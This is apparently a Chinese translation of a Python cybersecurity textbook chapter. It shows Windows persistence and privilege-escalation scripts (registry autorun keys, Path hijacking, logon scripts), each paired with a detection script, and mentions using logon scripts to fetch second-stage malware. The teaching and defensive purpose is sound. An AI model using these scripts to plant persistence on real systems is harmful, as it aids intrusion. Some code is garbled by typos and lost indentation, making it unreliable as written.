winreg.SetValueEx(key,"SecurityScan",0,winreg.REG_SZ,filepath)
```

第一行使用 `winreg` 的 `OpenKey` 函数创建注册表键的句柄。它接受四个参数：

- `key`：这接受现有键或配置单元键（`HKEY`）的 `winreg` 常量。代码当前设置为使用 `HKLM` 的常量。
- `sub_key`：这是相对于前一个键所需键的路径。当前设置为 `"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"`。

![Image 20](img/index-83_1.png)

**第 4 章** ■ **维持持久性 61**

- `reserved`：这始终为 `0`。
- `access`：这是键所需的访问级别。我们需要写级别访问，但也可以使用其他选项。

使用 `OpenKey` 生成的键，代码可以调用 `SetValueEx` 来创建自动运行键。此函数接受五个参数：

- `key`：这是由 `OpenKey` 创建的键。
- `value_name`：这是要设置的值的名称。代码使用 `SecurityScan`，类似于上一章中的计划任务。
- `reserved`：这始终为 `0`。
- `type`：这是与值关联的数据的数据类型。根据 [Microsoft 文档](https://docs.microsoft.com/en-us/windows/win32/sysinfo/registry-value-types)，`REG_SZ` 表示这是一个字符串。
- `value`：要保存的数据。这是程序的路径或应自动执行的命令。

### 运行代码

此程序旨在允许修改 `HKCU` 和 `HKLM` 配置单元中的注册表值。运行代码所需的权限取决于所选的配置单元。

`HKCU` 存储当前用户账户的配置信息，因此不需要特殊权限。另一方面，将 `reghive` 设置为 `HKLM` 运行代码需要管理员级别权限，因为它会影响系统的所有用户。


 
在将 `reghive` 和 `regpath` 的值设置为表示所需键之后，使用适当的权限运行代码。如果成功，代码将不会显示任何输出。但是，在注册表编辑器中检查目标键应该能看到更改，如图 4.5 所示。

**图 4.5：** 编辑后的 Autorun 键

**62**

**第 4 章** ■ **维持持久化**

此前，该注册表键仅显示默认值和四个命名值。现在，显示了一个名为 `SecurityScan` 的值，其值指向代码生成的可执行文件 `benign.exe`。该可执行文件现在应在系统启动时自动运行。

### 防御者的注册表监控

上一节讨论了在 Windows 注册表的 Autorun 键中添加值，以在重启或用户注销后实现持久化。在本节中，我们将探讨如何使用 Python 检测注册表中的这些 Autorun 键。

#### DetectRegistryAutorun.py

```
import winreg

def checkRegAutorun(hive,path):
    autoruns = []
    try:
        key = winreg.OpenKey(hive,path)
        numValues = winreg.QueryInfoKey(key)[1]
    except:
        return []
    for i in range(numValues):
        try:
            [name,data,_] = winreg.EnumValue(key,i)
        except:
            continue
        if len(name) > 0:
            autoruns.append([name,data])
    return autoruns

def printResults(hive,path,autoruns):
    print("Autoruns detected in %s\\%s" % (hive,path))
    for autorun in autoruns:
        print("\t%s: %s" % (autorun[0],autorun[1]))
    print()

hives = {
    "HKCU": winreg.HKEY_CURRENT_USER,
    "HKLM": winreg.HKEY_LOCAL_MACHINE}

paths = ["SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
         "SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"]

def checkAutoruns():
    for hive in hives:
        for path in paths:
            autoruns = checkRegAutorun(hives[hive],path)
            if autoruns:
                printResults(hive,path,autoruns)
```

**第 4 章** ■ **维持持久化 63**

```
# Check HKU hive
numKeys = winreg.QueryInfoKey(winreg.HKEY_USERS)[0]
for i in range(numKeys):
    subKey = winreg.EnumKey(winreg.HKEY_USERS,i)
    for path in paths:
        subpath = "%s\\%s" % (subKey,path)
        autoruns = checkRegAutorun(winreg.HKEY_USERS,subpath)
        if autoruns:
            printResults("HKU",subpath,autoruns)

checkAutoruns()
```

代码示例 `DetectRegistryAutorun.py` 读取并打印 Windows 注册表中每个 Autorun 位置的值。这使得检查在启动或登录时自动运行的任何可疑（或不需要的）项目成为可能。

#### 查询 Windows 注册表键

在上一节中，我们查看了 `HKCU` 和 `HKLM` 配置单元中两个不同位置的 Autorun 键。`checkAutoruns` 函数的第一部分旨在访问这些位置的值。

对于每个键，我们使用 `winreg` 的配置单元常量和 Autorun 键的相对路径调用 `checkRegAutorun`。然后调用 `OpenKey` 获取所需键的句柄。请注意，这次我们请求了对该键的只读访问权限。

使用 `winreg`，可以通过索引访问注册表键的值，但我们需要知道要检查的索引范围。这可以通过调用 `QueryInfoKey` 来实现，该函数将先前生成的键作为参数。

调用 `QueryInfoKey` 返回一个包含三个值的数组：

- 该键拥有的子键数量
- 该键拥有的值数量
- 该键上次修改的时间，以 1601 年 1 月 1 日以来的百纳秒为单位

此结果中的第二个值告诉我们需要在该键内遍历的值的数量。对于每个值，调用 `EnumValue` 并传入 `OpenKey` 调用生成的键和索引，会产生一组结果。

该组结果中的前两个值是值的名称和与其关联的数据。如果名称不为空（排除 Default 键），则将该值及其数据添加到 autorun 值数组中，供 `printResults` 函数稍后打印。

**64**

**第 4 章** ■ **维持持久化**

#### 搜索 HKU 配置单元

`HKLM` 和 `HKCU` 配置单元只是可以向系统添加 Autorun 键的三个位置中的两个。计算机还将在 `HKEY_USERS` (`HKU`) 配置单元中为每个已登录的账户和组缓存注册表键。

`HKU` 配置单元的结构与其他配置单元不同，其 `HKEY` 下的顶级键使用 SID 命名。搜索 `HKU` 配置单元中修改过的 Autorun 键需要遍历这些键。

同样，调用 `QueryInfoKey`（传入 `HKU` 配置单元常量）会产生三个输出值。此结果中的第一个值告诉我们 `HKU` 配置单元中存在的子键数量。然后，我们可以通过遍历此范围并调用 `EnumKey`（使用 `winreg` 的 `HKU` 常量和当前索引）来获取每个键的名称。

现在，我们有了账户的 SID，可以将其与 Autorun 键的相对路径结合，从 `HKU` 顶级键创建完整路径。将其传递给 `checkRegAutoruns` 会产生一个 Autorun 键列表，然后我们可以将其打印出来。

### 运行代码

以管理员身份使用 `python DetectRegistryAutorun.py` 运行此代码，应该会产生类似于以下结果（为便于阅读稍作编辑）：

```
>python DetectRegistryAutorun.py
Autoruns detected in HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
Adobe Reader Synchronizer:
    "C:\Program Files (x86)\Adobe\Acrobat Reader DC\Reader\AdobeCollabSync.exe"

Autoruns detected in HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
SecurityHealth:
    %windir%\system32\SecurityHealthSystray.exe
RtkAudUService:
    "C:\WINDOWS\System32\DriverStore\FileRepository\realtekservice.inf_amd64_bc81681eb27bc1ae\RtkAudUService64.exe" -background
WavesSvc:
    "C:\WINDOWS\System32\DriverStore\FileRepository\wavesapo8de.inf_amd64_f9e3e5f664173b9e\WavesSvc64.exe" -Jack
XMouseButtonControl:
    C:\Program Files\Highresolution Enterprises\X-Mouse Button Control\XMouseButtonControl.exe /notportable /delay
SecurityScan:
    C:\Users\hepos\Documents\Freelance\Wiley\Python for Cybersecurity\Chapter 5\Code\Temp\benign.exe
```

**第 4 章** ■ **维持持久化 65**

```
Autoruns detected in HKU\S-1-5-21-524849353-310586374-791561826-1001\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
Adobe Reader Synchronizer:
    "C:\Program Files (x86)\Adobe\Acrobat Reader DC\Reader\AdobeCollabSync.exe"
```

我们可以看到在上一节中插入的 `SecurityScan` Autorun 值，位于 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` Autorun 位置。此外，请注意 `HKCU` 和 `HKU` 位置之间的重复，因为当前用户账户的结果会同时出现在两者中。

## 劫持执行流程

修改 Windows 注册表中的 Autorun 键是实现持久化的几种选项之一。另一种选项是劫持合法进程的执行流程。

许多不同的程序由操作系统自动运行或用户定期运行，这些应用程序通常导入外部库来完成某些任务。通过将合法的应用程序或库替换为恶意的，可以确保恶意代码定期执行。

### 修改 Windows Path

大多数情况下，运行程序时——尤其是在终端中——你不会指定要执行的文件的精确位置。相反，你声明要运行的应用程序名称（例如 `python.exe`），并依靠操作系统来确定应该执行哪个文件。

在底层，大多数操作系统使用 `Path` 环境变量来执行此操作。`Path` 是操作系统搜索以查找具有正确名称的文件的目录列表。由于此搜索是先到先得，出现在 `Path` 中较早列出的目录中的文件具有更高的优先级，将优先于 `Path` 中较晚列出的目录中的文件被执行。

#### ChangePath.py

```
import os, winreg

def readPathValue(reghive,regpath):
    reg = winreg.ConnectRegistry(None,reghive)
    key = winreg.OpenKey(reg,regpath,access=winreg.KEY_READ)
```


 
 ```
index = 0
```

*未完待续*

## 维持持久化

*(续)*

```python
while True:
    val = winreg.EnumValue(key,index)
    if val[0] == "Path":
        return val[1]
    index += 1

def editPathValue(reghive,regpath,targetdir):
    path = readPathValue(reghive,regpath)
    if targetdir in path:
        return
    newpath = targetdir + ";" + path
    reg = winreg.ConnectRegistry(None,reghive)
    key = winreg.OpenKey(reg,regpath,access=winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key,"Path",0,winreg.REG_EXPAND_SZ,newpath)

# Modify user path
#reghive = winreg.HKEY_CURRENT_USER
#regpath = "Environment"
targetdir = os.getcwd()
#editPathValue(reghive,regpath,targetdir)

# Modify SYSTEM path
reghive = winreg.HKEY_LOCAL_MACHINE
regpath = "SYSTEM\CurrentControlSet\Control\Session Manager\Environment"
editPathValue(reghive,regpath,targetdir)
```

代码示例 `ChangePath.py` 旨在修改 Path 以实现恶意软件的持久化。通过向 Path 中添加位置，并将与合法且常用可执行文件同名的恶意软件放置在这些位置，任何对这些可执行文件的请求都会导致其同名的恶意版本运行。

#### 访问 Windows Path

Windows Path 可以从几个不同的位置访问，从哪里读取或修改它会影响其持久性。在 Windows 命令提示符中，Path 是一个环境变量，可以通过以下方式访问：

```
>echo %Path%
C:\Program Files (x86)\Common Files\Oracle\Java\javapath;C:\WINDOWS\syst em32;C:\WINDOWS;C:\WINDOWS\System32\Wbem;C:\WINDOWS\System32\WindowsPowe rShell\v1.0\;C:\WINDOWS\System32\OpenSSH\;C:\Program Files\PuTTY\; C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\;C:\Users\ hepos\AppData\Local\Programs\Python\Python39\;C:\Users\hepos\AppData\Loc al\Microsoft\WindowsApps
```

如所示，Windows 可执行文件的位置（System32 文件夹等）以及其他应用程序的目录都出现在 Windows Path 中。

Path 可以在命令提示符中修改，但这个环境变量只是临时的。任何对 Path 的持久修改都需要直接或间接修改 Windows 注册表。

前面显示的 Path 是通过连接两个注册表键的值得到的：

- `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment`
- `HKCU\Environment`

这些键中的每一个都包含一个名为 Path 的值，完整的 Path 由 HKLM 值后接 HKCU 值组成。这意味着 Windows 有一个适用于所有用户的 Path（主要是与 System32 相关的文件夹），以及每个用户的独立 Path。

在注册表中修改这两个 Path 值中的任何一个都会改变用户的 Path，而且每种方式都有优缺点。修改 HKLM 中的值影响范围更广、更有效（因为这些值在搜索顺序中位置更高），但需要管理员权限。另一方面，HKCU 值可以使用用户级权限修改，但影响较小。

#### 修改 Path

要向 Path 中添加目录，我们需要执行三个步骤：

1. 读取 Windows 注册表中当前 Path 的值。
2. 在 Path 中的所需位置添加目录。
3. 将修订后的 Path 值写入注册表。

`editPathValue` 函数执行整个过程，但第一步由 `readPathValue` 完成，它需要目标配置单元（HKLM 或 HKCU）的名称以及 Path 值的相对路径。

Python 的 `winreg` 库不允许通过名称访问注册表值，因此我们需要搜索 Path 值。与上一节一样，我们可以通过使用 `QueryInfoKey` 和 `EnumValue` 的组合遍历值列表来实现这一点。`EnumValue` 返回的第一个值是值的名称，因此如果它与 `"Path"` 匹配，`readPathValue` 函数将返回该值的内容。

了解了当前 Path 后，我们可以构建新的 Path 值。为了最大化修改后的 Path 的影响，我们将目标目录放在开头，使其在搜索顺序中更早出现。

有了新路径，我们就可以更新 Windows 注册表中的 Path 值。为此，我们需要使用 `OpenKey` 打开注册表键，同时请求 `KEY_SET_VALUE` 权限，这与之前调用该函数时不同，那时我们只需要读取访问权限或需要创建全新键的能力。

有了这个句柄，我们可以通过调用 `SetValueEx` 来设置 Path 的新值，参数如下：

- `key`：这是使用 `OpenKey` 生成的键句柄。
- `value_name`：这是要设置的值的名称（Path）。
- `reserved`：始终为 0。
- `type`：这是要设置的值的数据类型。这将是 `REG_EXPAND_SZ`，表示它是一个包含需要扩展的环境变量引用（如 `%WINDIR%`）的字符串。
- `value`：这是要设置的值（我们的新 Path）。

### 运行代码

如前所述，运行此代码所需的权限取决于要修改的注册表配置单元。修改 HKLM 中的路径需要管理员权限，而修改 HKCU 中的用户路径只需要用户级权限。

在 Windows 命令提示符中，打印 Path，运行 `ChangePath`，然后再打印一次 Path，如下所示：

```
>echo %Path%
C:\Program Files (x86)\Common Files\Oracle\Java\javapath;C:\WINDOWS\syst Em32;C:\WINDOWS;C:\WINDOWS\System32\Wbem;C:\WINDOWS\System32\WindowsPowe rShell\v1.0\;C:\WINDOWS\System32\OpenSSH\;C:\Program Files\PuTTY\; C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\;C:\Users\ hepos\AppData\Local\Programs\Python\Python39\;C:\Users\hepos\AppData\Loc al\Microsoft\WindowsApps

>python ChangePath.py

> echo %Path%
C:\Program Files (x86)\Common
Files\Oracle\Java\javapath;C:\WINDOWS\system32;C:\WINDOWS;C:\WINDOWS\Sys tem32\Wbem;C:\WINDOWS\System32\WindowsPowerShell\v1.0\;C:\WINDOWS\System 32\OpenSSH\;C:\Program Files\PuTTY\;
C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\;C:\Users\ hepos\AppData\Local\Programs\Python\Python39\;C:\Users\hepos\AppData\Loc al\Microsoft\WindowsApps
```

请注意，没有任何变化。原因是命令提示符使用的是存储在 Windows 注册表中的 Path 的本地副本，我们的更改不会传播。

然而，新的命令提示符实例将具有新的 Path，并且新的 Path 会立即显示在注册表编辑器中，如图 4.6 所示。

![Image 21](img/index-91_1.png)

**图 4.6：** 修改后的 path 值

随着 Path 的修改，我们已经为用恶意软件替代合法功能奠定了基础。然而，仍然有必要将恶意软件放置在指定位置，并将其命名为与合法应用程序相同的名称，这样才能发挥任何作用。

### 防御者的 Path 管理

Windows Path 记录在 Windows 注册表中，这意味着使用 Python 可以轻松访问和修改它。确定 Path 是否已被修改以及如何被修改则更为困难。

Windows 注册表中的值与文件的处理方式类似。如果你曾经不小心覆盖了重要文件，你就会知道文件没有记忆。一旦它们被覆盖，就消失了。这会带来问题，因为我们可以猜测 Path 是否已被修改，但我们无法总是确定它是如何被修改的。

#### 通过时间戳检测 Path 修改

与文件类似，Windows 注册表键具有最后修改时间戳。如果该时间戳是最近的，它可能指向一个已修改的 Path。请注意，这里说的是注册表*键*有时间戳，而不是注册表*值*。Windows Path 是 Environment 键下的值之一，最后修改时间戳适用于该键下的所有值。

**`DetectPathModificationRegistry.py`**

```python
import filetime,winreg
from datetime import datetime,timedelta
```


 
 ```python
delta = timedelta(weeks=2)

t = filetime.from_datetime(datetime.now()-

delta)

def checkTimeDelta(time):

if t<time:

return True

else:

return False
```

*续*

**70**

## 第 4 章 ■ 维持持久化

*(续)*

```python
def checkPath(hive,hivename,regpath):

try:

key = winreg.OpenKey(hive,regpath,access=winreg.KEY_READ) result = winreg.QueryInfoKey(key)

if checkTimeDelta(result[2]):

print("Path at %s\\%s has potentially been modified.

Current Path:" % (hivename,regpath))

val = winreg.QueryValueEx(key,"Path")[0]

for v in val.split(";"):

print("\t%s" % v)

except Exception as e:

return

def checkPaths():

# Check SYSTEM Path

checkPath(winreg.HKEY_LOCAL_MACHINE,"HKLM",

"SYSTEM\CurrentControlSet\Control\Session Manager\Environment")

# Check Current User Path

checkPath(winreg.HKEY_CURRENT_USER,"HKCU","Environment")

# Check User Paths

try:

numUsers = winregald.QueryInfoKey(winreg.HKEY_USERS)[0]

for i in range(numUsers):

userKey = winreg.EnumKey(winreg.HKEY_USERS,i)

regPath = "%s\\%s" % (userKey,"Environment") checkPath(winreg.HKEY_USERS,"HKU",regPath)

except Exception as e:

return

checkPaths()
```

代码示例 `DetectPathModificationRegistry.py` 通过时间戳检测 Path 的修改。`checkPaths` 函数遍历各种注册表配置单元，并对每个配置单元调用 `checkPath`。

在 `checkPath` 函数内部，调用 `QueryInfoKey` 执行时间戳查找。如前所述，此函数返回结果中的第三个值是最后修改时间戳，以 1601 年 1 月 1 日以来的百纳秒为单位。

该时间戳与当前时间进行比较，当前时间通过 `datetime` 模块获取，并使用 `winfiletime` 模块（在导入中引用为 `filetime`）的 `from_datetime` 函数转换为相同格式。

比较这两个时间，如果它们之间的差值超过某个阈值（当前代码中为两周），则脚本打印检测到潜在的 Path 修改，并输出当前的 Path。

这并不是特别有用。严格来说，我们只知道 Environment 键中的某个值在过去两周内被创建、修改或删除。

![Image 22](img/index-93_1.png)

![Image 23](img/index-93_2.png)

**第 4 章** ■ **维持持久化 71**

此外，我们只知道 Path 的新版本。虽然这可以检测上一节演示的 Path 修改，但如果有更好的方法就更好了。

#### 启用审计事件

Windows 为注册表键的修改定义了一个事件代码：`4657`。问题是此事件默认被禁用，这意味着我们需要在键被修改之前为感兴趣的注册表键激活监控。

可以作为本地安全策略或组安全策略的一部分启用审计，如图 4.7 所示。

**图 4.7：** 本地安全策略对话框

在图中，审核对象访问设置为无审核。将其设置为同时审核成功和失败尝试。

启用审计后，需要指定要监控的特定键。

在注册表编辑器中，右键单击左侧边栏中的 Environment 键，然后单击权限。这将打开权限对话框，如图 4.8 所示。

![Image 24](img/index-94_1.png)

![Image 25](img/index-94_2.png)

![Image 26](img/index-94_3.png)

**72**

## 第 4 章 ■ 维持持久化

**图 4.8：** 权限对话框

单击高级按钮将打开图 4.9 所示的高级安全设置对话框，我们需要其中的审计选项卡。

**图 4.9：** 高级安全设置对话框

![Image 27](img/index-95_1.png)

**第 4 章** ■ **维持持久化 73**

默认情况下，此处不显示任何内容，但可以通过单击添加按钮添加审计。在图 4.9 中，向所有人授予了完全控制权限，以审计此键和子键。

完成所有这些操作后，我们为 Windows 注册表中的一个值启用了审计。然而，这足以让我们使用 Windows 事件日志监控 Path 的修改。

#### 监控审计日志

为 Windows 注册表中的 Environment 键启用审计后，我们可以获得关于已更改 Path 值的更好信息。图 4.10 显示了在启用审计的情况下运行 `ChangePath.py` 后的示例事件。

**图 4.10：** 编辑的注册表值事件

在此事件记录中，我们获得了一些有用的信息，包括：

- 被编辑的键
- 执行编辑的进程的名称和 PID

**74**

## 第 4 章 ■ 维持持久化

- 被修改的值（Path）
- 旧的 Path 值
- 新的 Path 值

以下代码示例（称为 `DetectPathModificationEvent.py`）使用 Python 处理此事件记录并提取有用的信息。

**DetectPathModificationEvent.py**

```python
import win32evtlog

server = "localhost"

logtype = "Security"

flags = win32evtlog.EVENTLOG_FORWARDS_READ|\

win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID, filename=None):

logs = []

if not filename:

h = win32evtlog.OpenEventLog(server,logtype)

else:

h = win32evtlog.OpenBackupEventLog(server,filename)

while True:

events = win32evtlog.ReadEventLog(h,flags,0)

if events:

for event in events:

if event.EventID == eventID:

logs.append(event)

else:

break

return logs

def detectPathModification():

events = QueryEventLog(4657)

for event in events:

if event.StringInserts[5] == "Path":

key = event.StringInserts[4]

oldPath = event.StringInserts[9].split(";")

newPath = event.StringInserts[11].split(";")

additions = [d for d in newPath if d not in oldPath]

deletions = [d for d in oldPath if d not in newPath]

process = event.StringInserts[-

1]

pid = event.StringInserts[-

2]

print("Path at %s modified by %s (PID %s):" %

(key,process,pid))

if additions:

print("\tAdditions: ")

for a in additions:

print("\t\t%s" % a)
```

**第 4 章** ■ **维持持久化 75**

```python
if deletions:

print("\tDeletions: ")

for d in deletions:

print("\t\t%s" % d)

detectPathModification()
```

`detectPathModification` 函数使用 `QueryEventLog` 函数从 Windows 事件日志中提取事件 `4657` 的所有实例。然后提取 Path 的旧值和新值，并按分号分割为目录列表。

使用列表推导式，`additions` 和 `deletions` 变量分别填充添加到 Path 或从 Path 移除的值。在提取执行修改的进程的名称和 PID 后，打印事件的摘要。

### 运行代码

首先，在启用审计后运行 `ChangePath.py` 程序以更改 Path。然后，运行 `DetectPathModificationRegistry.py` 以产生类似于以下的结果：

```
>python DetectPathModificationRegistry.py

Path at HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environmen t has potentially been modified. Current Path:

C:\Program Files (x86)\Common Files\Oracle\Java\javapath

%SystemRoot%\system32

%SystemRoot%

%SystemRoot%\System32\Wbem

%SYSTEMROOT%\System32\WindowsPowerShell\v1.0\

%SYSTEMROOT%\System32\OpenSSH\

C:\Program Files\PuTTY\

Path at HKCU\Environment has potentially been modified. Current Path: C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 5

C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\

C:\Users\hepos\AppData\Local\Programs\Python\Python39\

C:\Users\hepos\AppData\Local\Programs\Python\Python38\Scripts\

C:\Users\hepos\AppData\Local\Programs\Python\Python38\

C:\Users\hepos\AppData\Local\Microsoft\WindowsApps

C:\Program Files\ffmpeg\bin

C:\Program Files (x86)\Nmap

Path at HKU\.DEFAULT\Environment has potentially been modified. Current Path:

%USERPROFILE%\AppData\Local\Microsoft\WindowsApps

Path at HKU\S- 1- 5- 21- 524849353- 310586374- 791561826- 1001\Environment has potentially been modified. Current Path:

C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 5
```

*续*

**76**


 
 # 第 4 章：维持持久化

*(续)*

```
C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\ C:\Users\hepos\AppData\Local\Programs\Python\Python39\

C:\ pigeon\AppData\Local\Programs\Python\Python38\Scripts\ C:\Users\hepos\AppData\Local\Programs\Python\Python38\

C:\Users\hepos\AppData\Local\Microsoft\WindowsApps

C:\Program Files\ffmpeg\bin

C:\Program Files (x86)\Nmap
```

如前所述，由于存在大量误报（并非所有这些路径都被修改过）且缺乏历史数据，这种方法的价值并不高。现在，在管理员命令提示符中运行 `DetectPathModificationEvent.py`。

```
>python DetectPathModificationEvent.py
```

```
Path at \REGISTRY\USER\S- 1- 5- 21- 524849353- 310586374- 791561826- 1001\Envir onment modified by C:\Users\hepos\AppData\Local\Programs\Python\Python39

\python.exe (PID 0x18a4):

Additions:

C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 5
```

显示的结果要有用得多。我们不仅知道路径被修改了，还知道修改的方式以及由哪个进程执行的。虽然这些修改被归因于 `python.exe`，但如果这些修改被证实是恶意的，我们就知道要查找恶意的 Python 脚本。

## 小结

在本章中，我们探讨了实现 MITRE ATT&CK 持久化战术目标的各种方法。我们使用 Python 在 Windows 注册表中创建和检测自动运行键，以及修改和检测 Windows 路径的变更。

## 建议练习

1. 修改 `RegAutorun.py`，使其在 HKU 配置单元中创建自动运行键。

2. 重新排列 Windows 路径的值可能与添加或删除目录一样具有破坏性。修改 `DetectPathModificationEvent.py` 以检测这种情况。

![图 28](img/index-99_1.png)

# 第 5 章：执行权限提升

上一章探讨了如何使用 Python 通过持久化机制来巩固攻击者在被入侵计算机上的立足点。在本章中，我们将讨论如何使用类似的技术来获取提升的权限或扩展访问权限。

本主题在 MITRE ATT&CK 框架的权限提升战术中有所涵盖。图 5.1 展示了该战术中的 13 种技术。

**图 5.1：** MITRE ATT&CK：权限提升

在这些技术中，本章将重点介绍引导或登录初始化脚本以及劫持执行流程。第一对示例将研究如何使用登录脚本来扩展权限，而第二对示例将演示如何劫持 Python 导入模块的搜索顺序。

本章的代码示例存档可在 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 找到，其中包含以下示例代码文件：

- `LogonScript.py`
- `DetectLogonScript.py`
- `win32evtlog.py`
- `PythonLibraryMismatch.py`

## 引导或登录初始化脚本

在上一章中，我们讨论了使用引导或登录自动启动执行来实现系统持久化。如果脚本以比创建它的用户更高的权限级别执行，则此技术也可用于权限提升。

然而，Windows 注册表中的自动运行键并不是确保在引导或用户登录时运行代码的唯一方式。Windows 和 Linux 也都支持登录脚本，它们提供几乎相同的功能，但设置方式略有不同。

### 创建恶意登录脚本

与自动运行脚本类似，Windows 登录脚本存储在 Windows 注册表中。然而，这些脚本的位置与自动运行键略有不同。

其中一个主要区别可以从这些脚本的名称中猜出。登录脚本仅由用户登录事件触发。这意味着在 `HKEY_LOCAL_MACHINE`（`HKLM`）配置单元中没有登录脚本的位置。登录脚本是在各个用户账户的账户特定配置单元中定义的。

#### LogonScript.py

```python
import winreg

# Windows logon script keys
#reghive = winreg.HKEY_CURRENT_USER
#regpath = = "Environment"
reghive = winreg.HKEY_USERS
userSID = "<userSID>"
regpath = userSID+"\Environment"
command = "cmd.exe"

# Add registry logon script
key = winreg.OpenKey(reghive,regpath,0,access=winreg.KEY_WRITE)
winreg.SetValueEx(key,"UserInitMprLogonScript",0,winreg.REG_SZ,command)
```

代码示例 `LogonScript.py` 旨在使用登录脚本确保在用户登录时运行代码。请注意，该代码可用于向 `HKCU` 配置单元或 `HKEY_USERS`（`HKU`）配置单元中的键添加登录脚本。

#### 使用登录脚本实现权限提升

权限提升可以指几种不同的情况。权限提升可以通过在系统上获得更高级别的权限来实现，例如从 Windows 上的用户级别提升到管理员或 SYSTEM 权限，或者通过获得对系统上新账户的访问权限来扩展访问范围。

Windows 登录脚本主要用于第二种情况，因为 `HKLM` 配置单元中没有登录脚本位置，而且在 `HKU` 中修改其他账户的键需要管理员级别的权限。然而，在当前用户或其他用户账户的上下文中自动运行代码的能力可以帮助攻击者在被入侵系统上扩大其影响范围。

#### 创建登录脚本

要创建用户登录脚本，我们需要在 Windows 注册表的 Environment 键中创建一个名为 `UserInitMprLogonScript` 的值，该值指向我们希望在登录时执行的命令。这可以通过以下两个命令完成：

```python
key = winreg.OpenKey(reghive,regpath,0,access=winreg.KEY_WRITE)
winreg.SetValueEx(key,"UserInitMprLogonScript",0,winreg.REG_SZ,command)
```

给定一个注册表配置单元和用户账户中 Environment 键的路径，`OpenKey` 调用会创建一个具有写访问权限的注册表键句柄，允许我们在其中定义新值。`SetValueEx` 调用使用此句柄来定义指向登录脚本的新值。

### 运行代码

与前面的示例一样，运行此代码所需的权限取决于正在修改的注册表配置单元。访问用户自己的配置数据（即 `HKCU`）只需要用户级别的权限，而在 `HKU` 配置单元中修改其他用户的数据则需要管理员访问权限。

此外，当运行脚本修改 `HKU` 中的值时，请确保目标位置对该账户实际可访问（即不在另一个用户账户的文档文件夹中）。通常，更好的做法是将终端命令作为登录脚本的目标，该命令会下载并运行第二阶段恶意软件。

如果你的系统上没有第二个用户账户，请设置一个并登录，以便 Windows 配置其注册表。然后，要获取该账户的 SID，请运行以下命令：

```
wmic useraccount where name=<USERNAME> get sid
```

在代码中将 `userSID` 的值设置为该 SID，在管理员命令提示符下运行代码，然后登录到新用户账户。你应该会看到一个命令提示符窗口打开，但在任务栏中最小化。

### 搜索登录脚本

Windows 登录脚本可能构成严重的安全风险，因为它们允许恶意代码在用户完成登录过程之前就在账户中运行。由于这些脚本是在 Windows 注册表中定义的，我们可以搜索注册表来检测和删除它们。

#### DetectLogonScript.py

```python 岁
import winreg

def checkValues(key,keyword):
    numValues = winreg.QueryInfoKey(key)[1]
    for i in range(numValues):
        try:
            values = winreg.EnumValue(key,i)
            if values[0] == keyword:
                return values[1]
        except Exception as e:
            continue
    return None

def checkLogonScripts():
    try:
        numUsers = winreg.QueryInfoKey(winreg.HKEY_USERS)[0]
        for i in range(numUsers):
```


 
 ```
userKey = winreg.EnumKey(winreg.HKEY_USERS,i)

regPath = "%s\\%s" % (userKey,"Environment") key = winreg.OpenKey(winreg.HKEY_USERS,regPath)

script = checkValues(key,"UserInitMprLogonScript") if script:

print("Logon script detected at HKU\\%s\\Environment:\

\n\t%s" % (userKey,script))

except:

return

checkLogonScripts()
```

## 执行权限提升

代码示例 `DetectLogonScript.py` 使用 Python 的 `winreg` 库来实现此功能。该代码与上一章演示的 `DetectRegistryAutorun.py` 脚本类似，但它查找的是不同的注册表值。

#### 识别自动运行键

在 Windows 注册表中，登录脚本可以在两个不同的位置定义：

- `HKCU/Environment`
- `HKU/<SID>/Environment`

由于 `HKCU` 的内容与 `HKU` 中某个账户的内容相同，`DetectLogonScripts` 仅搜索 `HKU` 配置单元。使用 `QueryInfoKey` 和 `EnumKey`，它遍历此配置单元中与各种账户 SID 关联的子键。

对于每个账户，脚本构建指向 `Environment` 键的路径，并将此路径和目标值名称传递给 `checkValues`。该函数确定值是否已设置，如果是，则返回与该值关联的数据以供打印。

### 运行代码

使用 `python DetectLogonScript.py` 运行代码（如果检查其他用户的 SID，则需要管理员权限），应产生类似以下输出：

```
>python DetectLogonScript.py

Logon script detected at HKU\S- 1- 5- 21- 524849353- 310586374- 791561826- 1004
\Environment:
cmd.exe
```

如所示，上一节生成的登录脚本被检测到。

## 劫持执行流程

计算机上运行的程序通常以不同的权限运行。

理想情况下，这意味着每个应用程序只拥有完成其工作所需的权限。然而，很多时候，应用程序被授予的访问权限和权力远远超过其所需。

授予某些应用程序的过多权限对于希望扩展或提升其权限的攻击者来说可能非常宝贵。如果恶意代码被具有提升权限的进程导入，它通常会以相同的权限运行。

### 注入恶意 Python 库

Python 的一大优势在于其强大的库阵列。通过简单的 `import` 语句，应用程序可以访问各种强大的功能。在本书中，Python 模块使我们能够使用几行 Python 代码实现复杂的攻击或防御。

然而，Python 库也可能成为应用程序的风险来源。如果 Python 脚本意外导入包含恶意代码的模块，即使脚本从未调用其任何函数，该代码也可能被执行。

#### Python 如何查找库

在上一章中，我们讨论了 Windows 操作系统如何查找未使用完整路径请求的文件。`Path` 环境变量列出了操作系统将查找给定名称文件的一组位置，第一个匹配该描述的文件就是所使用的文件。

当 Python 脚本导入库时，Python 采用类似的方法来查找该库。`PYTHONPATH` 描述了 Python 将查找请求模块的位置列表。

`PYTHONPATH` 的值可能因系统、已安装的 Python 版本以及是否被用户修改而异。它还基于 `PYTHONHOME` 变量的值。

要查看系统的 `PYTHONPATH`，请运行以下命令：

```
>python

>>> import sys

>>> sys.path

['',
'C:\\Users\\hepos\\AppData\\Local\\Programs\\Python\\Python39\\python39.
zip',
